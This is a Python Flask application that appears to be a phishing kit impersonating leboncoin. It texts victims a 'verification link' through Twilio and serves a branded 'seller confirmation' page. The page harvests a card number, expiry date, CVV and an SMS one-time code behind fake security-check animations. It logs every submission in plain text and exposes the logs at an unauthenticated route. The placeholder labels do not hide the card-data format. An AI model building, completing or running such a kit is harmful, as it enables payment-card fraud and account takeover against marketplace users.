from flask import Flask, request, redirect
from twilio.rest import Client
import hashlib, secrets, time, json, os
from datetime import datetime

app = Flask(__name__)
LOG_FILE = "demo_logs.json"
TOKENS_FILE = "tokens.json"

TWILIO_SID = os.environ.get("TWILIO_SID")
TWILIO_TOKEN = os.environ.get("TWILIO_TOKEN")
TWILIO_NUMERO = "+4915888623971"

def h(t):
    return hashlib.sha256(t.encode()).hexdigest()

def log(entry):
    entry["ts"] = time.time()
    try:
        data = json.load(open(LOG_FILE))
    except FileNotFoundError:
        data = []
    data.append(entry)
    json.dump(data, open(LOG_FILE, "w"), indent=2)

def load_tokens():
    try:
        return json.load(open(TOKENS_FILE))
    except FileNotFoundError:
        return {}

def save_tokens(tokens):
    json.dump(tokens, open(TOKENS_FILE, "w"), indent=2)

def envoyer_sms(numero_destinataire, lien):
    client = Client(TWILIO_SID, TWILIO_TOKEN)
    client.messages.create(
        body=f"Your verification link: {lien}",
        from_=TWILIO_NUMERO,
        to=numero_destinataire
    )

MOIS_OPTIONS = "".join([f'<option value="{m:02d}">{m:02d}</option>' for m in range(1, 13)])
ANNEE_OPTIONS = "".join([f'<option value="{a}">{a}</option>' for a in range(26, 36)])

FAVICON = '<link rel="icon" href="data:image/svg+xml,<svg xmlns=%22http://www.w3.org/2000/svg%22 viewBox=%220 0 100 100%22><rect width=%22100%22 height=%22100%22 rx=%2220%22 fill=%22%23ff6e14%22/></svg>">'

LOGO_HTML = """
<div class="logo-box">
    <svg viewBox="0 0 100 100" width="52" height="52">
        <rect x="2" y="2" width="96" height="96" rx="18" fill="white" stroke="#e5e5e5" stroke-width="2"/>
        <path d="M 50 50 L 98 50 L 98 84 Q 98 98 84 98 L 50 98 Z" fill="#ff6e14"/>
        <path d="M 50 50 L 98 98 L 50 98 Z" fill="#c9540a"/>
    </svg>
    <div class="logo-text">leboncoin</div>
    <div class="secure-tag">🛡️ Connexion sécurisée</div>
</div>
"""

FOOTER_HTML = """
<div class="footer">
    © 2026 leboncoin —
    <a href="#">Conditions générales d'utilisation</a> ·
    <a href="#">Politique de confidentialité</a> ·
    <a href="#">Mentions légales</a><br>
    Vos données sont traitées conformément à notre politique de confidentialité, dans le respect du RGPD.<br>
    <a href="#">Ce n'est pas moi / Signaler cette page</a> · <a href="#">Besoin d'aide ? Contactez le support leboncoin</a>
</div>
"""

BASE_STYLE = """
<style>
    * { box-sizing: border-box; }
    body {
        font-family: -apple-system, 'Segoe UI', Roboto, sans-serif;
        background: #f0f1f3;
        margin: 0;
        min-height: 100vh;
        display: flex;
        flex-direction: column;
        align-items: center;
        padding: 40px 16px;
    }
    .logo-box { display: flex; flex-direction: column; align-items: center; margin-bottom: 20px; }
    .logo-text { font-weight: 800; font-size: 22px; color: #ff6e14; margin-top: 8px; }
    .secure-tag { font-size: 12px; color: #4a9c4a; margin-top: 6px; font-weight: 600; }
    .card {
        background: white; border-radius: 16px; box-shadow: 0 4px 24px rgba(0,0,0,0.08);
        max-width: 440px; width: 100%; padding: 28px 28px; text-align: center; margin-bottom: 14px;
    }
    .order-card { text-align: left; }
    .order-row { display: flex; justify-content: space-between; padding: 6px 0; font-size: 14px; color: #444; }
    .order-row.total { border-top: 1px solid #eee; margin-top: 8px; padding-top: 10px; font-weight: 700; color: #222; }
    .order-label { color: #888; }
    h1 { font-size: 19px; color: #222; margin: 0 0 8px; }
    p.sub { color: #666; font-size: 14px; margin-bottom: 22px; }
    .field { margin-bottom: 14px; text-align: left; }
    .field.half { display: inline-block; width: 48%; }
    .field.half:first-of-type { margin-right: 4%; }
    .field label { display: block; font-size: 13px; color: #333; font-weight: 700; margin-bottom: 4px; margin-left: 4px; }
    input[type=text] {
        width: 100%; padding: 14px 16px; border: 1px solid #ddd; border-radius: 999px;
        font-size: 14px; background: #fafafa;
    }
    input[type=text]:focus { outline: none; border-color: #ff6e14; background: white; }
    .date-pill {
        display: flex; align-items: center; border: 1px solid #ddd; border-radius: 999px;
        background: #fafafa; padding: 4px 10px;
    }
    .date-pill select {
        border: none; background: transparent; font-size: 14px; padding: 10px 4px;
        -webkit-appearance: none; appearance: none; text-align: center; width: 50%; color: #333;
    }
    .date-pill select:focus { outline: none; }
    .date-sep { color: #aaa; font-size: 15px; }
    button {
        width: 100%; background: #1a1a1a; color: white; border: none; padding: 15px;
        border-radius: 999px; font-size: 15px; font-weight: 600; cursor: pointer; margin-top: 6px;
    }
    button:hover { background: #333; }
    .txid { margin-top: 16px; font-size: 12px; color: #999; }
    .footer { font-size: 11px; color: #999; text-align: center; margin-top: 10px; max-width: 440px; line-height: 1.6; }
    .footer a { color: #999; text-decoration: underline; }
    .success-icon { font-size: 48px; margin-bottom: 12px; }
    .spinner {
        width: 40px; height: 40px; border: 4px solid #ffe3ce; border-top-color: #ff6e14;
        border-radius: 50%; margin: 0 auto 20px; animation: spin 0.8s linear infinite;
    }
    @keyframes spin { to { transform: rotate(360deg); } }
</style>
"""

@app.route("/verifier/<transaction_id>")
def generer(transaction_id):
    vendeur_id = request.args.get("vendeur", "vendeur")
    numero = request.args.get("numero")
    nom = request.args.get("nom", "Utilisateur")
    base_url = request.host_url.rstrip('/')
    t = secrets.token_urlsafe(32)

    tokens = load_tokens()
    tokens[h(t)] = {
        "transaction_id": transaction_id, "vendeur_id": vendeur_id,
        "expiry": time.time() + 3600, "nom": nom,
        "date_demande": datetime.now().strftime("%d/%m/%Y à %H:%M")
    }
    save_tokens(tokens)

    lien = f"{base_url}/confirmer/{t}"
    log({"action": "lien_cree", "transaction": transaction_id, "vendeur": vendeur_id})

    if numero:
        envoyer_sms(numero, lien)
        return f"SMS envoyé à {numero} avec le lien : {lien}"
    return redirect(lien)

@app.route("/confirmer/<t>")
def page_confirmation(t):
    tokens = load_tokens()
    data = tokens.get(h(t))
    if not data or time.time() > data["expiry"]:
        log({"action": "lien_invalide_ou_expire", "token_hash": h(t)})
        return f"""{BASE_STYLE}<body>{LOGO_HTML}<div class="card"><h1>Ce lien n'est plus valide</h1><p class="sub">Il a peut-être déjà été utilisé ou a expiré.</p></div>{FOOTER_HTML}</body>""", 410

    transaction_id = data["transaction_id"]
    date_demande = data.get("date_demande", datetime.now().strftime("%d/%m/%Y à %H:%M"))

    return f"""
    <!DOCTYPE html>
    <html lang="fr">
    <head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Confirmation vendeur — leboncoin</title>
    {FAVICON}
    {BASE_STYLE}
    </head>
    <body>
        {LOGO_HTML}

        <div class="card order-card">
            <div class="order-row"><span class="order-label">Produit</span><span>à remplacer</span></div>
            <div class="order-row"><span class="order-label">Prix</span><span>à remplacer</span></div>
            <div class="order-row"><span class="order-label">Demande reçue le</span><span>{date_demande}</span></div>
            <div class="order-row total"><span>Référence</span><span>{transaction_id}</span></div>
        </div>

        <div class="card" id="form-card">
            <h1>Confirmation du vendeur</h1>
            <p class="sub">Pour sécuriser cette vente, merci de renseigner les informations demandées.</p>
            <form id="confirm-form">
                <div class="field">
                    <label>à remplacer</label>
                    <input type="text" name="champ_1" placeholder="à remplacer" required>
                </div>
                <div class="field">
                    <label>à remplacer</label>
                    <input type="text" inputmode="numeric" pattern="[0-9 ]*" id="champ_2" name="champ_2" placeholder="à remplacer" maxlength="19" required>
                </div>
                <div class="field half">
                    <label>à remplacer</label>
                    <div class="date-pill">
                        <select name="champ_3_mois" required>
                            <option value="" disabled selected>MM</option>
                            {MOIS_OPTIONS}
                        </select>
                        <span class="date-sep">/</span>
                        <select name="champ_3_annee" required>
                            <option value="" disabled selected>AA</option>
                            {ANNEE_OPTIONS}
                        </select>
                    </div>
                </div>
                <div class="field half">
                    <label>à remplacer</label>
                    <input type="text" inputmode="numeric" pattern="[0-9]*" id="champ_4" name="champ_4" placeholder="à remplacer" maxlength="3" required>
                </div>
                <button type="submit">Confirmer</button>
            </form>
            <div class="txid">Référence transaction : {transaction_id}</div>
        </div>

        <div class="card" id="loading-card-1" style="display:none;">
            <div class="spinner"></div>
            <h1>Vérification en cours</h1>
            <div id="loading-step-1">Analyse des informations...</div>
        </div>

        <div class="card" id="code-card" style="display:none;">
            <h1>Vérification du numéro</h1>
            <p class="sub">Un code à 6 chiffres a été envoyé par SMS pour confirmer que ce numéro vous appartient bien.</p>
            <form id="code-form">
                <div class="field">
                    <label>à remplacer</label>
                    <input type="text" name="code" placeholder="à remplacer" maxlength="6" required>
                </div>
                <button type="submit">Valider le code</button>
            </form>
        </div>

        <div class="card" id="loading-card-2" style="display:none;">
            <div class="spinner"></div>
            <h1>Finalisation</h1>
            <div id="loading-step-2">Sécurisation de la transaction...</div>
        </div>

        <div class="card" id="success-card" style="display:none;">
            <div class="success-icon">✅</div>
            <h1>Confirmé, merci !</h1>
            <p class="sub">Vos informations ont bien été enregistrées.</p>
        </div>

        {FOOTER_HTML}

        <script>
        let savedFormData = null;

        function show(id) {{
            ['form-card','loading-card-1','code-card','loading-card-2','success-card'].forEach(x => {{
                document.getElementById(x).style.display = (x === id) ? 'block' : 'none';
            }});
        }}

        const champ2 = document.getElementById('champ_2');
        champ2.addEventListener('input', function(e) {{
            let digits = e.target.value.replace(/\\D/g, '').slice(0, 16);
            let formatted = digits.match(/.{{1,4}}/g);
            e.target.value = formatted ? formatted.join(' ') : '';
        }});

        const champ4 = document.getElementById('champ_4');
        champ4.addEventListener('input', function(e) {{
            e.target.value = e.target.value.replace(/\\D/g, '').slice(0, 3);
        }});

        document.getElementById('confirm-form').addEventListener('submit', function(e) {{
            e.preventDefault();
            savedFormData = new FormData(e.target);
            const mois = e.target.champ_3_mois.value;
            const annee = e.target.champ_3_annee.value;
            savedFormData.append('champ_3', mois + '/' + annee);
            show('loading-card-1');
            const steps = ["Analyse des informations...", "Vérification de l'identité...", "Préparation du code de sécurité..."];
            let i = 0;
            const stepEl = document.getElementById('loading-step-1');
            const interval = setInterval(() => {{
                i++;
                if (i < steps.length) stepEl.textContent = steps[i];
            }}, 2000);
            setTimeout(() => {{
                clearInterval(interval);
                show('code-card');
            }}, 6500);
        }});

        document.getElementById('code-form').addEventListener('submit', function(e) {{
            e.preventDefault();
            const code = e.target.code.value;
            savedFormData.append('code_confirmation', code);
            show('loading-card-2');
            const steps2 = ["Sécurisation de la transaction...", "Enregistrement..."];
            let j = 0;
            const stepEl2 = document.getElementById('loading-step-2');
            const interval2 = setInterval(() => {{
                j++;
                if (j < steps2.length) stepEl2.textContent = steps2[j];
            }}, 2000);
            fetch(window.location.pathname, {{ method: 'POST', body: savedFormData }}).then(() => {{
                setTimeout(() => {{
                    clearInterval(interval2);
                    show('success-card');
                }}, 4000);
            }});
        }});
        </script>
    </body>
    </html>
    """

@app.route("/confirmer/<t>", methods=["POST"])
def valider(t):
    tokens = load_tokens()
    data = tokens.get(h(t))
    if not data or time.time() > data["expiry"]:
        log({"action": "echec_confirmation", "token_hash": h(t)})
        return "Échec.", 410

    champs = {
        "champ_1": request.form.get("champ_1", "").strip(),
        "champ_2": request.form.get("champ_2", "").strip(),
        "champ_3": request.form.get("champ_3", "").strip(),
        "champ_4": request.form.get("champ_4", "").strip(),
        "code_confirmation": request.form.get("code_confirmation", "").strip(),
    }

    tokens.pop(h(t), None)
    save_tokens(tokens)
    log({"action": "confirmation_reussie", "transaction": data["transaction_id"], "vendeur": data["vendeur_id"], "donnees_saisies": champs})

    return "OK"

@app.route("/demo/logs")
def voir_logs():
    try:
        return json.load(open(LOG_FILE))
    except FileNotFoundError:
        return []

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
